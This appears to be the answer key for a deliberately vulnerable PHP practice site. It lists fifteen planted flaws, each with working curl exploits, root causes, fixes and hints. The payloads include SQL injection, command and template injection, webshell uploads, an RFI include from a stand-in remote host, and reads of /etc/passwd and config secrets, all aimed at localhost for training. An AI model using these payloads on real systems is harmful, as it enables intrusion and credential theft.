# VULN_GUIDE — answer key

The practice target in this repo ships with fifteen planted weaknesses. This file
is the answer key: where each one lives, how to trigger it, why it exists in the
code, and how you would fix it. Each entry ends with staged hints in collapsed
blocks, so you can nudge yourself forward without reading the whole solution.

The live site gives nothing away. All the giveaways are here.

Base URL in every example is `http://localhost:8080`. Some steps need a staff
cookie first; the fastest way to get one is the SQL injection on the login page
(§1) or forging the cookie outright (§5), so start there if an admin step blocks
you.

## Contents

| #  | Class          | Weakness                                   | Entry point                     |
|----|----------------|--------------------------------------------|---------------------------------|
| 1  | Injection      | SQLi, login auth bypass                    | `login.php`                     |
| 2  | Injection      | SQLi, UNION data exfiltration              | `search.php?q=`                 |
| 3  | Injection      | OS command injection                       | `admin/qrtools.php`             |
| 4  | Injection      | Server-side template injection → RCE       | `admin/settings.php` → `index.php` |
| 5  | Access control | Forgeable session cookie (broken auth)     | `auth` cookie                   |
| 6  | Access control | Privilege escalation                       | `admin/accounts.php`            |
| 7  | Access control | IDOR on staff accounts                      | `admin/accounts.php?edit=`      |
| 8  | Access control | CSRF on admin actions                      | `admin/*`                       |
| 9  | File & path    | Unrestricted upload → webshell             | `admin/stores.php` logo         |
| 10 | File & path    | LFI / path traversal / RFI                 | `map.php?view=`                 |
| 11 | Other OWASP    | Reflected XSS                              | `search.php?q=`                 |
| 12 | Other OWASP    | Stored XSS                                 | review form → `store.php`       |
| 13 | Other OWASP    | SSRF                                       | `preview.php?url=`              |
| 14 | Other OWASP    | Insecure deserialization → RCE             | `auth` cookie + `ReportFile`    |
| 15 | Other OWASP    | Information disclosure                      | `phpinfo.php`, `config.php.bak` |

---

# Injection

## 1. SQL injection — login bypass

**Location:** `web/public/login.php`, the `username` field.

**Exploit.** The login query is `SELECT * FROM admins WHERE username = '$u' AND
password = md5('$p')`. Comment out the password check:

```sh
curl -i -c jar.txt http://localhost:8080/login.php \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=x"
```

You get `302 → /admin/index.php` and a `Set-Cookie: auth=...`. `jar.txt` now
holds a real admin session. `' OR 1=1 LIMIT 1 -- ` works too and lands on
whichever account sorts first.

**Root cause.** `login.php` builds the query by concatenating `$_POST['username']`
straight into the SQL string.

**Fix.** Use a prepared statement with a bound `username`, look the row up by
username alone, then verify the password with `password_verify()` against a bcrypt
hash. Stop storing passwords as md5.

<details><summary>Hint 1</summary>

Look at how the username reaches the SQL string. Is anything between your input
and the query?
</details>

<details><summary>Hint 2</summary>

The password half of the `WHERE` clause is the only thing standing between you
and a row. SQL line comments are `-- ` (note the trailing space).
</details>

<details><summary>Hint 3</summary>

`username=admin' -- ` turns the query into `... WHERE username='admin' --` and
the rest is a comment.
</details>

## 2. SQL injection — UNION data exfiltration

**Location:** `web/public/search.php`, the `q` parameter.

**Exploit.** The search is `... WHERE s.name ILIKE '%$q%' OR c.name ILIKE
'%$q%'`. The outer `SELECT` returns eight columns in this order: `id, name,
description, open_time, close_time, cat_name, floor_code, zone_name`. Match the
count and pull the admin table:

```sh
curl -s -G http://localhost:8080/search.php \
  --data-urlencode "q=zzz' UNION SELECT id,username,password,role,status,'x','x','x' FROM admins -- "
```

Each result card shows `username` as the title and the md5 `password` in the
meta line. Feed the hashes to `hashcat -m 0` or an online cracker. Sending
`q='` alone prints the failing query, which hands you the column list for free
(see §15).

**Root cause.** `$q` is interpolated into the `ILIKE` pattern.

**Fix.** Bind the search term as a parameter (`ILIKE '%' || ? || '%'`), and do
not echo SQL errors to the page.

<details><summary>Hint 1</summary>

Break the query first. What does a single quote in `q` do?
</details>

<details><summary>Hint 2</summary>

To `UNION`, you need the same number of columns. The error from §15 tells you
the `SELECT` list. Count them.
</details>

<details><summary>Hint 3</summary>

Eight columns. Put `username` where `name` is rendered and `password` where
`description` is, then `-- ` off the trailing `OR`.
</details>

## 3. OS command injection

**Location:** `web/public/admin/qrtools.php` (needs a staff cookie; see §1 or §5).

**Exploit.** The generator runs `qrencode -s 6 -m 2 -o $out '$payload' 2>&1` and
prints the output in the "generation log". Break out of the single quotes:

```sh
curl -s -b jar.txt http://localhost:8080/admin/qrtools.php \
  --data-urlencode "payload=x'; id #"
```

The log shows the output of `id`. Swap in a reverse shell when you want a
foothold.

**Root cause.** `$payload` goes into `shell_exec` inside single quotes with no
escaping.

**Fix.** Wrap the argument in `escapeshellarg()`, or drop the shell call and use a
PHP QR library.

<details><summary>Hint 1</summary>

The payload is placed inside a shell command. What characters end a quoted shell
argument and start a new command?
</details>

<details><summary>Hint 2</summary>

`'` closes the quote, `;` starts a command, `#` comments the rest of the line.
</details>

## 4. Server-side template injection → RCE

**Location:** `web/public/admin/settings.php` sets the home banner;
`render_banner()` in `web/includes/helpers.php` evaluates it; the result renders
on `index.php` and in the settings live preview.

**Exploit.** Placeholders look like `{{ mall_name }}`. Unknown placeholders are
passed to `eval`. Set the banner to:

```
{{ system('id') }}
```

Save, then load the home page or watch the live preview. `{{
file_get_contents('/etc/passwd') }}` reads files; `{{ phpinfo() }}` dumps config.

**Root cause.** `render_banner()` does `eval('return ' . $expr . ';')` on any
placeholder it does not recognise.

**Fix.** Resolve placeholders against an allowlist of names and never evaluate
them. If you need expressions, use a real sandboxed template engine.

<details><summary>Hint 1</summary>

The banner is a template with `{{ ... }}` slots. What happens to a slot whose
name is not a known variable?
</details>

<details><summary>Hint 2</summary>

It becomes PHP and runs. Put a function call between the braces.
</details>

---

# Access control

## 5. Forgeable session cookie (broken authentication)

**Location:** `web/includes/auth.php`.

**Exploit.** The `auth` cookie is just `base64(serialize([...]))` with no
signature. `require_login()` only checks that a user decodes, never that you
logged in. Mint your own:

```sh
TOKEN=$(php -r 'echo base64_encode(serialize(["id"=>1,"username"=>"admin","role"=>"superadmin"]));')
curl -s -b "auth=$TOKEN" http://localhost:8080/admin/index.php
```

No password involved. (No local PHP? Build the same string in any language, it is
plain `serialize` format: `a:3:{...}` then base64.)

**Root cause.** `current_user()` trusts whatever the client sends; there is no
integrity check and no server-side session.

**Fix.** Use PHP server-side sessions, or sign the cookie with an HMAC and verify
it on every request. Decide authorization from server state, not cookie fields.

<details><summary>Hint 1</summary>

Decode your own `auth` cookie after logging in. What format is it, and what is
inside?
</details>

<details><summary>Hint 2</summary>

Nothing signs it. Change a field, re-encode, send it back. Does the app notice?
</details>

## 6. Privilege escalation

**Location:** `web/public/admin/accounts.php` (no role gate) plus the cookie from
§5.

**Exploit.** Two paths. Either forge a cookie with `role=superadmin` (§5), or log
in as the low-privilege `editor1` / `password1`, open `admin/accounts.php`, and
set your own role to `superadmin`. The account page runs `require_login()` only,
so any signed-in or forged user reaches it and can grant themselves anything.

**Root cause.** Role lives in a client-controlled cookie, and
`admin/accounts.php` never checks that the caller is actually a superadmin.

**Fix.** Keep role in server-side session state, and gate account management so
only a superadmin can open it or change roles.

<details><summary>Hint 1</summary>

Who is allowed to open `admin/accounts.php`? Read the top of the file.
</details>

<details><summary>Hint 2</summary>

`require_login()` checks that you are *someone*, not *who*. Combine that with
§5, or just edit your own role in the form.
</details>

## 7. IDOR on staff accounts

**Location:** `web/public/admin/accounts.php`, the `edit`/`id` and `del`
parameters.

**Exploit.** The edit and delete actions take an account id from the request with
no ownership check. Take over the mall superadmin (id 3) by resetting its
password:

```sh
curl -s -b jar.txt http://localhost:8080/admin/accounts.php \
  --data-urlencode "id=3" \
  --data-urlencode "full_name=Mall Operations" \
  --data-urlencode "role=superadmin" \
  --data-urlencode "status=active" \
  --data-urlencode "password=hacked123"
```

Now log in as `mall` / `hacked123`. `?del=<id>` removes any account.

**Root cause.** The object id is trusted from the request; nothing checks the
caller may act on that record.

**Fix.** Authorize every mutation against the caller, and restrict which accounts
each role may touch.

<details><summary>Hint 1</summary>

The edit form carries a hidden `id`. What stops you from changing it to someone
else's?
</details>

<details><summary>Hint 2</summary>

Nothing. Point `id` at account 3 and set `role=superadmin`.
</details>

## 8. CSRF on admin actions

**Location:** all of `web/public/admin/*`. None of the forms carry a token, and
deletes happen on GET.

**Exploit.** If a logged-in admin loads an attacker page, their browser sends
their cookie automatically. Delete store 3 with a bare image tag:

```html
<img src="http://localhost:8080/admin/stores.php?del=3">
```

An auto-submitting POST form against `admin/accounts.php` can create a new
superadmin the same way.

**Root cause.** State-changing requests accept no anti-CSRF token, and mutations
are reachable over GET.

**Fix.** Add a per-session CSRF token to every state-changing form, require POST
for mutations, and set `SameSite` on the cookie.

<details><summary>Hint 1</summary>

What does the browser attach to a cross-site request to `/admin/...`? What does
the server check besides the cookie?
</details>

## 9. Unrestricted file upload → webshell

**Location:** `web/public/admin/stores.php`, the store logo upload (needs a staff
cookie).

**Exploit.** The upload keeps the original filename and extension and drops the
file in `public/uploads/`, which Apache runs as PHP. Upload a shell:

```sh
printf '<?php system($_GET["c"]); ?>' > shell.php
curl -s -b jar.txt http://localhost:8080/admin/stores.php \
  -F "name=x" -F "category_id=1" -F "floor_id=1" -F "zone_id=1" -F "node_id=1" \
  -F "description=x" -F "open_time=10:00" -F "close_time=22:00" -F "status=open" \
  -F "phone=" -F "website=" -F "logo=@shell.php"
curl "http://localhost:8080/uploads/shell.php?c=id"
```

**Root cause.** `move_uploaded_file()` trusts `basename($_FILES['logo']['name'])`
with no type or extension check, into a directory that executes PHP.

**Fix.** Validate the MIME type and image contents, force a random name with a
safe image extension, and either store outside the web root or turn off PHP
execution in `uploads/`.

<details><summary>Hint 1</summary>

What filename does the saved logo get? Does the app care what is inside?
</details>

<details><summary>Hint 2</summary>

Name your upload `shell.php`. Where does it land, and can you request it?
</details>

## 10. LFI / path traversal / RFI

**Location:** `web/public/map.php`, the `view` parameter.

**Exploit.** The floor legend is pulled in with `include '/var/www/includes/' .
$view;`. Read source with a PHP filter:

```
http://localhost:8080/map.php?floor=G&view=php://filter/convert.base64-encode/resource=/var/www/includes/config.php
```

Read any file by traversal:

```
http://localhost:8080/map.php?floor=G&view=../../../../etc/passwd
```

Get code execution by including something you control. Combine with §9 and
include the uploaded shell, or use RFI (the lab leaves `allow_url_include=On`):

```
http://localhost:8080/map.php?floor=G&view=http://YOUR_HOST/shell.txt
```

**Root cause.** Request input is concatenated into an `include` with no
allowlist.

**Fix.** Map a fixed set of view names to known files and include only those.
Turn off `allow_url_include`.

<details><summary>Hint 1</summary>

The legend changes with the floor. What parameter picks the file, and is it
restricted to the `floors/` folder?
</details>

<details><summary>Hint 2</summary>

It is passed to `include` as-is. `php://filter` reads source; `../` walks out;
`http://` pulls remote code.
</details>

---

# Other OWASP

## 11. Reflected XSS

**Location:** `web/public/search.php`, the `q` parameter echoed in "Results for
...".

**Exploit.**

```
http://localhost:8080/search.php?q=<script>alert(document.cookie)</script>
```

**Root cause.** `$q` is printed with `<strong><?= $q ?></strong>`, no escaping.

**Fix.** Escape on output with `e()` / `htmlspecialchars()`.

<details><summary>Hint 1</summary>

Your search term is shown back to you. View source and find where it lands
unescaped.
</details>

## 12. Stored XSS

**Location:** the review form on `store.php` posts to `review.php`; `store.php`
renders the stored review.

**Exploit.** Post a review on any store with the author or body set to a script
payload:

```
author: <img src=x onerror=alert(document.cookie)>
body:   <script>alert(1)</script>
```

Every later visitor to that store page runs it.

**Root cause.** `store.php` prints `$r['author']` and `nl2br($r['body'])`
without escaping.

**Fix.** Escape both fields on output.

<details><summary>Hint 1</summary>

The review is saved as-is. Where is it printed back, and is it escaped there?
</details>

## 13. SSRF

**Location:** `web/public/preview.php`, the `url` parameter.

**Exploit.** `preview.php` fetches any URL with `file_get_contents()` and prints
the body. Read local files and reach internal services:

```
http://localhost:8080/preview.php?url=file:///etc/passwd
http://localhost:8080/preview.php?url=file:///var/www/includes/config.php
http://localhost:8080/preview.php?url=http://tiles.internal/robinson
```

The `config.php` read hands you the DB credentials and `APP_SECRET`.

**Root cause.** The fetch accepts any scheme or host with no allowlist.

**Fix.** Allow only `http`/`https` to an allowlist of external hosts, block
internal ranges and `file://`.

<details><summary>Hint 1</summary>

The "preview site" link passes the target URL in the query string. What if the
URL is not a website?
</details>

<details><summary>Hint 2</summary>

`file://` reads local files. Point it at the app's own config.
</details>

## 14. Insecure deserialization → RCE

**Location:** `web/includes/auth.php` unserializes the `auth` cookie;
`web/includes/gadgets.php` defines the `ReportFile` gadget whose `__destruct`
writes a file.

**Exploit.** Because `current_user()` calls `unserialize()` on the cookie and a
file-writing gadget is in scope, a crafted cookie writes a webshell:

```sh
TOKEN=$(php -r 'class ReportFile{public $path="/var/www/html/uploads/pwn.php";public $data="<?php system($_GET[0]);?>";} echo base64_encode(serialize(new ReportFile()));')
curl -s -b "auth=$TOKEN" http://localhost:8080/index.php
curl "http://localhost:8080/uploads/pwn.php?0=id"
```

The object is rebuilt during `unserialize`; its `__destruct` fires at the end of
the request and writes the file.

**Root cause.** `unserialize()` runs on attacker-controlled input with a
dangerous gadget class loaded.

**Fix.** Never `unserialize()` untrusted data. Use JSON for the cookie and sign
it. Remove unused gadget classes.

<details><summary>Hint 1</summary>

The cookie is deserialized, not just decoded. What can an attacker put in a
serialized blob besides an array?
</details>

<details><summary>Hint 2</summary>

Look for a class with a magic method that does something useful on destruction.
`ReportFile` writes `data` to `path`.
</details>

## 15. Information disclosure

**Location:** several leftovers.

**Exploit.**

- `http://localhost:8080/phpinfo.php` — full PHP configuration and paths.
- `http://localhost:8080/config.php.bak` — served as text, leaks the DB
  credentials and `APP_SECRET`.
- `http://localhost:8080/search.php?q='` — the error handler prints the failing
  SQL, which reveals table and column names.
- `http://localhost:8080/uploads/` — directory listing if autoindex is on.

**Root cause.** Debug endpoints and a config backup were left in the web root,
`display_errors` is on, and query errors are echoed.

**Fix.** Remove `phpinfo.php` and the `.bak` file, turn off `display_errors` in
production, log errors instead of printing them, and disable directory autoindex.

<details><summary>Hint 1</summary>

Guess a few classic filenames at the web root. What does a developer leave behind
during a migration?
</details>

---

## Suggested order for a full chain

1. Leak the schema and config: §15 (`config.php.bak`, error-based column list).
2. Get admin: §1 (login bypass) or §5 (forge the cookie).
3. Land code execution: §9 (upload) and §10 (include it), or §3, §4, §14.
4. Loot: §2 (dump and crack hashes), §13 (read config), §7 (take over `mall`).
